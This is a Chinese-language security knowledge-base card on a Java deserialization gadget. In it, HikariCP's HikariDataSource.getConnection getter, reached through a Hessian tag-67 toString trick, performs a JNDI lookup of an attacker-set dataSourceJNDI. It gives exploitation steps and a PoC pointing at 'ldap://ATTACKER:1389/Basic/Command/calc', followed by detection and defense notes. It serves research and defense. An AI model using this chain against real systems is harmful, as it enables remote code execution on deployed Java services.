---
id: web-java-deser-hikari-datasource-getconnection-jndi
title: HikariCP HikariDataSource.getConnection getter 触发 JNDI：HikariPool 初始化按 dataSourceJNDI 执行 InitialContext.lookup
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: hikari-datasource-getconnection-jndi
aliases:
- HikariDataSource getConnection JNDI
- dataSourceJNDI lookup
- HikariPool initializeDataSource
- HikariCP getter 链
- Hessian toString Hikari JNDI
- com.zaxxer.hikari.HikariDataSource
tags:
- java
- jndi
- hikaricp
- jdbc
- gadget
- deserialization
- getter
- hessian
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V806
  verified_at: '2026-11-15T07:41:25+08:00'
  notes: 已对照原文图20-38核对：MyBean.toString 遍历 getter（图21）、HikariDataSource.getConnection→new HikariPool(this)（图30）、HikariPool/PoolBase 构造末尾 initializeDataSource（图29/31）、dataSourceJNDI 非空→InitialContext.lookup（图32 调试栈）、改造 Hessian2Output.writeString 置 buffer[0]=67 与 writeObjectBegin 置 buffer[1]=67 的 tag 67 构造（图33-38）均与原文一致。已修正原文未支持的一句：原文网鼎杯 hessian2 节未给出 calc/RCE 回显，SnakeYAML 返回体属另一道 ljcrt 题，PoC 段已如实改写。dedup 为 new，knowledge 中无 HikariDataSource.getConnection→dataSourceJNDI 既有卡。未在本机复跑。
---

## 一句话结论

HikariCP 的 `HikariDataSource.getConnection()` 是一个 public getter：任何会枚举并调用 getter 的 toString 桥（Rome `ToStringBean` 类实现或题目自带的同类 Bean）触发它时，会 `new HikariPool(this)` → `PoolBase` 构造 → `initializeDataSource()`，若字段 `dataSourceJNDI` 非空即执行 `new InitialContext().lookup(dataSourceJNDI)`；攻击者把 `dataSourceJNDI` 设为攻击者 RMI/LDAP 地址即可完成 JNDI 注入。

## 原理

- `HikariDataSource.getConnection()`：若未关闭且 `fastPathPool`/`pool` 为空，进入同步块，`this.validate()` 后 `this.pool = result = new HikariPool(this)`；`getConnection` 本身是 getter 名称（`getXxx`），可被基于 `BeanIntrospector.getPropertyDescriptorsWithGetters` 的 toString 桥（Rome `ToStringBean`、CTF 中仿写的 `MyBean` 等）当作属性读取方法反射调用。
- `HikariPool(HikariConfig config)` 调用 `super(config)` 进入 `PoolBase(HikariConfig)`，构造末尾执行 `this.initializeDataSource()`。
- `PoolBase.initializeDataSource()` 读取 `config.getDataSourceJNDI()`；当 `dataSourceJNDI != null && dataSource == null` 时执行 `InitialContext ic = new InitialContext(); dataSource = (DataSource) ic.lookup(dataSourceJNDI);`。异常被包装为 `HikariPool.PoolInitializationException`，不影响 lookup 已经发出。
- 因此 `HikariDataSource` 对象本身就是“getter 触发的 JNDI 请求”：`dataSourceJNDI` 完全由攻击者设置（setter 或字段赋值），不需要目标存在可利用的 JDBC 驱动或真实数据库——lookup 在建立任何 JDBC 连接之前发生。
- 触发桥：在 Hessian 反序列化中，用 tag 67（`'C'`）制造 `readString` 长度错位，`Hessian2Input.expect` 在异常信息里拼接对象触发 `toString`；只要 toString 是“遍历 getter 并 invoke”的实现（Rome ToStringBean 这类桥），就会调用到 `getConnection`。同样的 sink 也可被 Fastjson/Jackson getter 调用、其他反序列化库的 toString/hashCode 入口触发。

## 触发条件

- 目标 classpath 含 HikariCP（Spring Boot 默认连接池，常见）。
- 存在会把对象 `toString` 或 getter 调用出来的桥：Rome `ToStringBean` 风格的通用桥，或业务/题目自带的“遍历 getter”类。
- 攻击者能把 `HikariDataSource` 实例及其 `dataSourceJNDI` 字段放进序列化对象图（构造端直接 `ds.setDataSourceJNDI("ldap://...")`）。
- 目标可向攻击者 JNDI 服务出站，且 JDK 的 JNDI 策略允许该 lookup（高版本需配合本地 ObjectFactory/二次 gadget 的返回体）。
- Hessian 入口需要能发送原始字节（或使用改造过的 `Hessian2Output` 生成带 tag 67 的流）。

## 利用步骤

1. 确认目标有 Hessian（或其他能触发 toString/getter 的）反序列化入口与 HikariCP 依赖。
2. 构造 `HikariDataSource`，`setDataSourceJNDI("ldap://ATTACKER:1389/xxx")`（或 `rmi://`）。
3. 把该对象放入桥 Bean（Rome `ToStringBean` 或题目自带的遍历 getter 类）的字段中，同时提供桥所需的 beanClass。
4. 生成恶意流：用改造后的 `Hessian2Output.writeString`（对特定前缀字符串写出 tag 67）或在正常流前插入 `0x43`，使目标 `Hessian2Input.expect` 路径调用桥的 `toString`。
5. 目标 `toString` 反射调用 `getConnection` → `new HikariPool(this)` → `initializeDataSource()` → `lookup(dataSourceJNDI)`；在攻击者 LDAP/RMI 上确认请求。
6. 按 JDK 版本选择 JNDI 返回体落地利用（远程 codebase / 本地工厂 + 二次 gadget）。

## PoC

构造端（原文方式，节选）：

```java
HikariDataSource ds = new HikariDataSource();
ds.setDataSourceJNDI("ldap://ATTACKER:1389/Basic/Command/calc");

// MyBean 为题目提供的 toString 桥：遍历 beanClass 的 getter 并 invoke
Object o = new MyBean("", "", ds, HikariDataSource.class);

ByteArrayOutputStream bo = new ByteArrayOutputStream();
Hessian2Output out = new Hessian2Output(bo);
out.writeString("aaa");     // 改造版 Hessian2Output：对 "aaa" 前缀写出 tag 67
out.writeObject(o);         // 序列化对象图
out.flushBuffer();
```

触发端调用栈（原文调试）：

```text
HikariDataSource.getConnection -> new HikariPool(this)
HikariPool(HikariConfig) -> PoolBase(HikariConfig) -> initializeDataSource()
initializeDataSource() -> new InitialContext().lookup(dataSourceJNDI)
```

原文网鼎杯 hessian2 一节只展示到 `getConnection` → `HikariPool` → `initializeDataSource` → `lookup(dataSourceJNDI)` 的调试栈与 payload 构造，未给出该题最终的 RCE 回显；文中另一道 Dest0g3 ljcrt 题才展示了 SnakeYAML ResourceRef 的 JNDI 返回体配合（见 c3p0 卡）。未在本机执行。

## 变体与关联

- [[web-java-deserialization-jndi-hikaricp-metricregistry-hikarijndifactory]]：HikariCP 的另一组 JNDI 原语——`HikariConfig.setMetricRegistry(String)` 直接 lookup，以及 `HikariJNDIFactory` 把 JNDI Reference 转成 JDBC/H2 二次入口；本卡是 `HikariDataSource.getConnection` 这个 getter sink，二者互补。
- [[web-java-deser-jackson-logback-jndiconnectionsource-lookup]]：同为 `getConnection` getter 触发 JNDI 的 Logback 版本，可对比“getter 名 + 内部初始化即 lookup”的 sink 模式。
- [[web-java-deser-hessian2-protocol-error-tostring-trigger]]：Hessian tag 67 伪造导致 `expect` 拼接调用 `toString` 的触发原语。
- [[web-java-deser-hessian-jndi-outbound-chains]]：同类 Hessian 出网 JNDI 链（Spring/Rome/Resin/XBean）；本卡补 HikariCP sink。
- 变体：`dataSourceJNDI` 也可用 `rmi://`；若目标不出网，可改用 `HikariJNDIFactory` 的本地工厂路线把 lookup 转成可控 JDBC URL；getter 桥可换成 Rome `ToStringBean`/`EqualsBean`、Jackson getter 调用或其他反序列化库的 toString 入口。
- 边界：classpath 无 HikariCP、toString 桥不调用 `getConnection`、`dataSourceJNDI` 为空/`dataSource` 已设置、JNDI 出站被禁时链断；`getConnection` 抛出的异常若无 catch 可能中断后续 getter 枚举，但不影响 lookup 已触发。

## 检测与防御

- 检测：反序列化流量/对象图中出现 `com.zaxxer.hikari.HikariDataSource`、`dataSourceJNDI`、`HikariPool` 等特征；JVM 发起 `ldap://`/`rmi://` lookup；Hessian 请求首字节为 0x43 且长度字段异常。
- 检测：`InitialContext.lookup` 调用栈来自 `PoolBase.initializeDataSource`（Hikari 连接池初始化不应伴随外部 JNDI 请求）。
- 防御：反序列化入口类允许列表（拒绝 HikariDataSource 等非业务数据类）；不把连接池配置对象放进反序列化/JSON 多态可达的类型；禁止 JNDI 出站与远程 codebase；升级 JDK 并保持 JNDI 信任默认关闭只能抬高门槛，不能替代类过滤。
